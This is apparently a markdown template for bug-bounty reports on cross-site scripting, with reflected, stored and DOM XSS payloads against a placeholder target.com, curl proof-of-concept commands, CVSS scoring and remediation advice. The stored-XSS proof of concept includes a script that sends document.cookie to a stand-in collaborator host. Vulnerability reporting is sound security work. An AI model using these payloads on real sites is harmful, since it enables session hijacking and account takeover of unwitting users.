# XSS Report Template

## Title
`[Reflected|Stored|DOM] XSS in [endpoint] allows [impact] via [parameter]`

---

## Summary
A [reflected/stored/DOM-based] Cross-Site Scripting vulnerability exists in [asset/endpoint] that allows an attacker to execute arbitrary JavaScript in the context of a victim's browser session.

## Vulnerability Details
- **Type**: CWE-79: Cross-site Scripting ([Reflected/Stored/DOM])
- **URL/Asset**: [exact URL]
- **Parameter**: [parameter name]
- **Severity**: [Medium/High/Critical] (CVSS: X.X)

## Steps to Reproduce

### Reflected XSS
1. Navigate to `https://target.com/search?q=test`
2. Replace the `q` parameter value with: `"><script>alert(document.domain)</script>`
3. Full URL: `https://target.com/search?q="><script>alert(document.domain)</script>`
4. Observe: JavaScript executes showing the domain name

### Stored XSS
1. Log in to the application at `https://target.com/login`
2. Navigate to profile settings: `https://target.com/settings/profile`
3. In the [bio/name/field] field, enter: `<script>alert(document.domain)</script>`
4. Save the profile
5. Visit the profile page: `https://target.com/user/[username]`
6. Observe: JavaScript executes on every page view

### DOM XSS
1. Navigate to `https://target.com/page#<img src=x onerror=alert(document.domain)>`
2. Observe: JavaScript executes via DOM manipulation

## HTTP Request
```
[PASTE FULL HTTP REQUEST]
```

## HTTP Response
```
[PASTE RELEVANT RESPONSE SHOWING PAYLOAD REFLECTION]
```

## Proof of Concept
```bash
# Reflected XSS
curl -s "https://target.com/search?q=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E"

# Stored XSS (two steps)
# Step 1: Store payload
curl -X POST https://target.com/api/profile \
  -H "Authorization: Bearer TOKEN" \
  -d '{"bio": "<script>fetch(\"https://COLLABORATOR/?c=\"+document.cookie)</script>"}'

# Step 2: Trigger (any user viewing the profile)
curl https://target.com/user/attacker_profile
```

## Impact
An attacker can execute arbitrary JavaScript in the browser of any user who [views the page / clicks the link]. This enables:
- **Session hijacking**: Steal session cookies via `document.cookie`
- **Credential theft**: Inject fake login forms to capture passwords
- **Account takeover**: Perform actions on behalf of the victim
- **Data exfiltration**: Read sensitive page content and send to attacker

## CVSS Guidance
- Reflected: AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N = **6.1**
- Stored (user context): AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N = **5.4**
- Stored (admin context): AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N = **9.0**

## Suggested Remediation
- Implement context-aware output encoding for all user-supplied data
- Deploy Content Security Policy (CSP) headers to restrict script execution
- Use framework-provided XSS protection mechanisms (e.g., auto-escaping in templates)
